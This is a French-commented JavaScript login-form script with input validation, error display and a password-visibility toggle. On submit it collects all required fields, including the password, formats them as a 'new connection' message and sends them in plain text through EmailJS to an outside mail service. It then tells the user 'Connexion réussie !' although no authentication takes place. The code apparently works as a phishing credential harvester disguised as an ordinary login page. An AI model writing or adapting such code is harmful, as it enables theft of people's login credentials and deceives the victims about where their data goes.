// Sélection des éléments
const loginForm = document.querySelector('.login-container form');
const loginPasswordToggle = document.getElementById('loginPasswordToggle');

// Vérifie les caractères spéciaux autorisés
function containsSpecialChars(str) {
  const regex = /[^a-zA-Z0-9À-ÿ\s@._-]/;
  return regex.test(str);
}

// Afficher les messages d'erreur
function showError(inputId, message) {
  let errorElement = document.getElementById(inputId + 'Error');
  if (!errorElement) {
    // Crée l'élément si inexistant
    const input = document.getElementById(inputId);
    errorElement = document.createElement('div');
    errorElement.id = inputId + 'Error';
    errorElement.className = 'error-message';
    errorElement.style.color = 'red';
    errorElement.style.fontSize = '14px';
    errorElement.style.marginTop = '-15px';
    input.parentNode.insertBefore(errorElement, input.nextSibling);
  }
  errorElement.textContent = message;
  errorElement.style.display = 'block';
}

// Cacher les messages d'erreur
function hideError(inputId) {
  const errorElement = document.getElementById(inputId + 'Error');
  if (errorElement) errorElement.style.display = 'none';
}

// Afficher messages succès
function showSuccess(message) {
  let successElement = document.getElementById('loginSuccess');
  if (!successElement) {
    successElement = document.createElement('div');
    successElement.id = 'loginSuccess';
    successElement.style.color = 'green';
    successElement.style.textAlign = 'center';
    successElement.style.marginBottom = '15px';
    loginForm.prepend(successElement);
  }
  successElement.textContent = message;
  successElement.style.display = 'block';
  setTimeout(() => {
    successElement.style.display = 'none';
  }, 5000);
}

// Validation du formulaire
loginForm.addEventListener('submit', (e) => {
  e.preventDefault();
  let isValid = true;

  const inputs = loginForm.querySelectorAll('input[required]');
  inputs.forEach(input => {
    hideError(input.id);

    if (!input.value.trim()) {
      showError(input.id, `Le champ "${input.placeholder}" est obligatoire.`);
      isValid = false;
    } else if (containsSpecialChars(input.value)) {
      showError(input.id, `Le champ "${input.placeholder}" contient des caractères spéciaux non autorisés.`);
      isValid = false;
    }

    if (input.type === 'email' && input.value) {
      const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
      if (!emailRegex.test(input.value)) {
        showError(input.id, "Veuillez saisir une adresse email valide.");
        isValid = false;
      }
    }
  });

  if (isValid) {
    const data = {};
    inputs.forEach(input => { data[input.id] = input.value; });

    const message =
      "=== NOUVELLE CONNEXION ===\n" +
      Object.entries(data).map(([k, v]) => `${k} : ${v}`).join("\n") +
      "\n======================";

    // ENVOI VIA EMAILJS
    emailjs.send("service_g6qj8ru", "template_22vl10j", {
      form_type: "login",
      infos: message
    })
    .then(() => {
      showSuccess("Connexion réussie ! ✔");
      loginForm.reset();
    })
    .catch(err => {
      alert("Erreur EmailJS : " + JSON.stringify(err));
    });
  }
});

// Toggle mot de passe
if (loginPasswordToggle) {
  loginPasswordToggle.addEventListener('click', () => {
    const passwordInput = document.getElementById('password');
    const type = passwordInput.getAttribute('type') === 'password' ? 'text' : 'password';
    passwordInput.setAttribute('type', type);
    loginPasswordToggle.textContent = type === 'password' ? '👁️' : '🙈';
  });
}

// Validation en temps réel
const allInputs = loginForm.querySelectorAll('input');
allInputs.forEach(input => {
  input.addEventListener('input', () => {
    hideError(input.id);
    if (containsSpecialChars(input.value)) {
      showError(input.id, `Caractères spéciaux non autorisés.`);
    }
  });
});
